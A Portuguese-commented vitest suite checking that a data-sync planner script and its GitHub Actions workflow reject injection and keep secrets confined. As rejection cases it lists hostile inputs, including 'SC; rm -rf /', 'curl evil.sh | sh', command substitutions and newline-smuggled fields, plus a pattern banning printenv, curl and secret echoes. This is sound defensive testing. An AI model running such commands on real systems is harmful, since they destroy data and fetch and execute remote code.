// Missão 3F, frente A: o workflow nacional é seguro por construção. Testes SEM rede, SEM segredos e SEM executar o workflow.
// Duas camadas: (1) o planejador `scripts/sync-plan.mjs` (decisão de rodar/gravar e validação das entradas) e
// (2) o arquivo YAML (estrutura: trava, concorrência, SHA, ausência de interpolação em `run:`, segredos só no passo de gravação).
import { readFileSync } from 'node:fs';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import path from 'node:path';
import { describe, expect, it } from 'vitest';
import { formatOutput, parseUfs, planSync } from '../../../../../scripts/sync-plan.mjs';

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '../../../../..');
const YAML = readFileSync(path.join(ROOT, '.github/workflows/sync-national-data.yml'), 'utf8');
const PLAN_SCRIPT = path.join(ROOT, 'scripts/sync-plan.mjs');

const manual = (extra = {}) => ({ EVENT_NAME: 'workflow_dispatch', ...extra });
const cron = (extra = {}) => ({ EVENT_NAME: 'schedule', ...extra });

describe('planejador: padrão é teste (dry-run)', () => {
  it('disparo manual sem nenhuma entrada: roda em teste, região Sul', () => {
    const p = planSync(manual());
    expect(p).toMatchObject({ ok: true, run: true, dryRun: true, uf: '', region: 'Sul' });
  });
  it('disparo manual com dry_run=true: teste', () => {
    expect(planSync(manual({ INPUT_DRY_RUN: 'true' }))).toMatchObject({ run: true, dryRun: true });
  });
  it('pedir gravação sem SYNC_WRITE_ENABLED é ERRO e não executa nada (nunca rebaixa em silêncio)', () => {
    const p = planSync(manual({ INPUT_DRY_RUN: 'false' }));
    expect(p).toMatchObject({ ok: false, run: false, exitCode: 1 });
  });
  it('só grava com dry_run=false E SYNC_WRITE_ENABLED=true', () => {
    expect(planSync(manual({ INPUT_DRY_RUN: 'false', SYNC_WRITE_ENABLED: 'true' }))).toMatchObject({ ok: true, run: true, dryRun: false });
    expect(planSync(manual({ INPUT_DRY_RUN: 'true', SYNC_WRITE_ENABLED: 'true' }))).toMatchObject({ run: true, dryRun: true });
    expect(planSync(manual({ SYNC_WRITE_ENABLED: 'true' }))).toMatchObject({ run: true, dryRun: true }); // sem pedir gravação: continua teste
  });
  it('dry_run com valor estranho é erro', () => {
    for (const v of ['maybe', '1', 'TRUE', 'false;', '$(id)']) expect(planSync(manual({ INPUT_DRY_RUN: v }))).toMatchObject({ ok: false, exitCode: 2 });
  });
});

describe('planejador: trava SYNC_SCHEDULE_ENABLED', () => {
  it('agendamento sem a variável não roda (nem em teste)', () => {
    expect(planSync(cron())).toMatchObject({ ok: true, run: false });
    expect(planSync(cron({ SYNC_WRITE_ENABLED: 'true' }))).toMatchObject({ run: false });
  });
  it('só o texto exato "true" habilita (nada de 1, yes, TRUE, espaço no meio)', () => {
    for (const v of ['', 'false', '1', 'yes', 'TRUE', 'True', 'on', 'true false', ' ']) expect(planSync(cron({ SYNC_SCHEDULE_ENABLED: v })).run, JSON.stringify(v)).toBe(false);
    expect(planSync(cron({ SYNC_SCHEDULE_ENABLED: 'true' })).run).toBe(true);
  });
  it('agendamento habilitado roda em TESTE, a menos que SYNC_WRITE_ENABLED=true', () => {
    expect(planSync(cron({ SYNC_SCHEDULE_ENABLED: 'true' }))).toMatchObject({ run: true, dryRun: true, region: 'Sul' });
    expect(planSync(cron({ SYNC_SCHEDULE_ENABLED: 'true', SYNC_WRITE_ENABLED: 'true' }))).toMatchObject({ run: true, dryRun: false });
  });
  it('no agendamento, a entrada dry_run (vazia) NUNCA decide: grava só por SYNC_WRITE_ENABLED', () => {
    expect(planSync(cron({ SYNC_SCHEDULE_ENABLED: 'true', INPUT_DRY_RUN: '', INPUT_UF: '' })).dryRun).toBe(true);
    expect(planSync(cron({ SYNC_SCHEDULE_ENABLED: 'true', INPUT_DRY_RUN: 'false' })).dryRun).toBe(true);
  });
  it('evento desconhecido não roda', () => {
    for (const e of ['', 'push', 'pull_request', 'workflow_run', undefined]) expect(planSync({ EVENT_NAME: e })).toMatchObject({ ok: false, run: false });
  });
});

describe('planejador: validação das UFs e ausência de injeção', () => {
  it('normaliza maiúsculas, espaços e repetições', () => {
    expect(parseUfs(' sc , pr,SC ')).toEqual({ ufs: ['SC', 'PR'] });
    expect(planSync(manual({ INPUT_UF: 'sc,pr' }))).toMatchObject({ uf: 'SC,PR', region: '' });
  });
  it('vazio vira região Sul', () => {
    expect(parseUfs('')).toEqual({ ufs: [] });
    expect(parseUfs('   ')).toEqual({ ufs: [] });
  });
  it('todas as 27 UFs são aceitas; sigla inexistente não', () => {
    const all = 'AC,AL,AP,AM,BA,CE,DF,ES,GO,MA,MT,MS,MG,PA,PB,PR,PE,PI,RJ,RN,RS,RO,RR,SC,SP,SE,TO';
    expect(parseUfs(all).ufs).toHaveLength(27);
    for (const bad of ['XX', 'SC,ZZ', 'BR', 'EU']) expect(parseUfs(bad).error, bad).toBeTruthy();
  });
  const attacks = [
    'SC; rm -rf /', '$(id)', '`id`', 'SC && curl evil.sh | sh', 'SC|cat', 'SC\nrun=true', 'SC\r\ndry_run=false', '--region Sul', '--uf SC',
    '../../x', "SC'; echo pwned; '", 'SC${IFS}x', '"SC"', 'S', 'SCP', 'SC,', ',SC', 'SC,,PR', 'a'.repeat(200), 'SC\u0000', '%0a', 'SC#',
  ];
  it('nenhum valor perigoso é aceito, e a mensagem de erro não repete o valor recebido', () => {
    for (const a of attacks) {
      const p = planSync(manual({ INPUT_UF: a }));
      expect(p.ok, JSON.stringify(a)).toBe(false);
      expect(p.run).toBe(false);
      if (a.trim().length > 4) expect(p.reason).not.toContain(a.trim()); // valores curtos (ex.: "S") coincidem por acaso com o texto fixo
      expect(p.uf).toBe('');
    }
  });
  it('a saída é sempre exatamente 4 linhas chave=valor com caracteres seguros', () => {
    const plans = [planSync(manual()), planSync(manual({ INPUT_UF: 'sc,pr' })), planSync(cron({ SYNC_SCHEDULE_ENABLED: 'true' })), planSync(cron()), planSync(manual({ INPUT_UF: 'x;y' }))];
    for (const p of plans) {
      const lines = formatOutput(p).split('\n');
      expect(lines).toHaveLength(4);
      expect(lines.map((l) => l.split('=')[0])).toEqual(['run', 'dry_run', 'uf', 'region']);
      for (const l of lines) expect(l).toMatch(/^[a-z_]+=[A-Za-z,]*$|^(run|dry_run)=(true|false)$/);
    }
  });
});

describe('planejador como processo (como o workflow o chama)', () => {
  const run = (env) => spawnSync(process.execPath, [PLAN_SCRIPT], { env: { PATH: process.env.PATH, ...env }, encoding: 'utf8' });
  it('manual padrão: exit 0, run=true, dry_run=true', () => {
    const r = run(manual());
    expect(r.status).toBe(0);
    expect(r.stdout.trim().split('\n')).toEqual(['run=true', 'dry_run=true', 'uf=', 'region=Sul']);
  });
  it('agendado sem a trava: exit 0 mas run=false', () => {
    const r = run(cron());
    expect(r.status).toBe(0);
    expect(r.stdout).toContain('run=false');
  });
  it('gravação sem SYNC_WRITE_ENABLED: exit 1 e run=false', () => {
    const r = run(manual({ INPUT_DRY_RUN: 'false' }));
    expect(r.status).toBe(1);
    expect(r.stdout).toContain('run=false');
  });
  it('UF com injeção: exit 2 e o valor não aparece na saída nem no erro', () => {
    const r = run(manual({ INPUT_UF: '$(touch /tmp/pwned)' }));
    expect(r.status).toBe(2);
    expect(r.stdout + r.stderr).not.toContain('touch');
  });
});

/** Quebra o YAML em passos (linhas "      - " no nível dos passos) e devolve { name, text }. */
function steps() {
  const body = YAML.slice(YAML.indexOf('    steps:\n') + '    steps:\n'.length);
  const parts = body.split(/^(?= {6}- )/m).filter((s) => s.trim());
  return parts.map((text) => ({ name: /name:\s*(.+)/.exec(text)?.[1]?.trim() ?? text.split('\n')[0].trim(), text }));
}
/** Conteúdo de cada bloco `run:` (uma linha ou bloco literal). */
function runBlocks() {
  const lines = YAML.split('\n');
  const out = [];
  for (let i = 0; i < lines.length; i += 1) {
    const m = /^(\s*)(?:- )?run:\s*(.*)$/.exec(lines[i]);
    if (!m) continue;
    if (m[2] === '|' || m[2] === '>') {
      const indent = m[1].length;
      const block = [];
      for (let j = i + 1; j < lines.length && (lines[j].trim() === '' || lines[j].search(/\S/) > indent); j += 1) block.push(lines[j]);
      out.push(block.join('\n'));
    } else out.push(m[2]);
  }
  return out;
}

describe('workflow YAML: estrutura segura', () => {
  it('há blocos run (sanidade do analisador)', () => {
    expect(runBlocks().length).toBeGreaterThanOrEqual(4);
  });
  it('NENHUM ${{ }} dentro de run: (entradas só por env)', () => {
    for (const b of runBlocks()) expect(b).not.toContain('${{');
  });
  it('toda action é fixada por SHA completo de 40 hex', () => {
    const uses = [...YAML.matchAll(/^\s*- uses:\s*(\S+)/gm)].map((m) => m[1]);
    expect(uses.length).toBeGreaterThanOrEqual(2);
    for (const u of uses) expect(u, u).toMatch(/^[\w.-]+\/[\w.-]+@[0-9a-f]{40}$/);
  });
  it('concurrency: grupo fixo e sem cancelar execução em andamento', () => {
    expect(YAML).toMatch(/^concurrency:\n\s+group:\s*sync-national-data\n\s+cancel-in-progress:\s*false/m);
  });
  it('permissões mínimas (somente leitura do conteúdo)', () => {
    expect(YAML).toMatch(/^permissions:\n\s+contents:\s*read\s*$/m);
    expect(YAML).not.toMatch(/contents:\s*write|permissions:\s*write-all/);
  });
  it('o job só inicia no agendamento com SYNC_SCHEDULE_ENABLED == true', () => {
    expect(YAML).toMatch(/^\s+if:\s*github\.event_name != 'schedule' \|\| vars\.SYNC_SCHEDULE_ENABLED == 'true'\s*$/m);
  });
  it('o disparo manual tem dry_run=true como padrão', () => {
    expect(YAML).toMatch(/dry_run:\n\s+description:[^\n]*\n\s+type: boolean\n\s+default: true/);
  });
  it('o planejador roda ANTES de qualquer passo de sincronização e não recebe segredos', () => {
    const s = steps();
    const iPlan = s.findIndex((x) => x.text.includes('scripts/sync-plan.mjs'));
    const iSync = s.findIndex((x) => x.text.includes('scripts/sync.mjs'));
    expect(iPlan).toBeGreaterThan(-1);
    expect(iPlan).toBeLessThan(iSync);
    expect(s[iPlan].text).not.toContain('secrets.');
  });
  it('o passo de teste usa --dry-run, só roda com dry_run == true e NÃO recebe segredos', () => {
    const t = steps().find((x) => x.name.includes('teste, sem gravar'));
    expect(t).toBeTruthy();
    expect(t.text).toContain("steps.plan.outputs.dry_run == 'true'");
    expect(t.text).toContain('--dry-run');
    expect(t.text).not.toContain('secrets.');
    expect(t.text).not.toContain('SUPABASE');
  });
  it('o passo de gravação só roda com run == true e dry_run == false, e sem --dry-run', () => {
    const w = steps().find((x) => x.name.includes('GRAVA'));
    expect(w).toBeTruthy();
    expect(w.text).toContain("steps.plan.outputs.run == 'true'");
    expect(w.text).toContain("steps.plan.outputs.dry_run == 'false'");
    expect(w.text).not.toContain('--dry-run');
  });
  it('os segredos aparecem SOMENTE no passo de gravação', () => {
    const withSecrets = steps().filter((x) => x.text.includes('secrets.'));
    expect(withSecrets).toHaveLength(1);
    expect(withSecrets[0].name).toContain('GRAVA');
    expect(YAML.match(/secrets\./g)).toHaveLength(2); // SUPABASE_URL e SUPABASE_SERVICE_ROLE_KEY, nada mais
  });
  it('o passo de gravação exige segredos e contato (falha cedo, sem imprimir valores)', () => {
    const w = steps().find((x) => x.name.includes('GRAVA')).text;
    for (const v of ['OVERPASS_CONTACT', 'SUPABASE_URL', 'SUPABASE_SERVICE_ROLE_KEY']) expect(w).toContain(`: "\${${v}:?`);
  });
  it('logs sem exposição: nada de set -x, printenv, env ou echo de segredo', () => {
    for (const b of runBlocks()) {
      expect(b).not.toMatch(/set\s+-[a-z]*x/);
      expect(b).not.toMatch(/\bprintenv\b|(^|\s)env\s*($|\|)|\bcurl\b|echo[^\n]*(SUPABASE|KEY|TOKEN|SECRET)/);
    }
  });
  it('argumentos montados em array (sem divisão de palavras) e variáveis sempre entre aspas', () => {
    const w = steps().find((x) => x.name.includes('GRAVA')).text;
    expect(w).toContain('args=(osm)');
    expect(w).toContain('node scripts/sync.mjs "${args[@]}"');
    expect(w).toContain('"$PLAN_UF"');
  });
  it('a checagem não persiste credenciais do GITHUB_TOKEN e o npm ci ignora scripts', () => {
    expect(YAML).toContain('persist-credentials: false');
    expect(YAML).toContain('npm ci --ignore-scripts');
  });
});
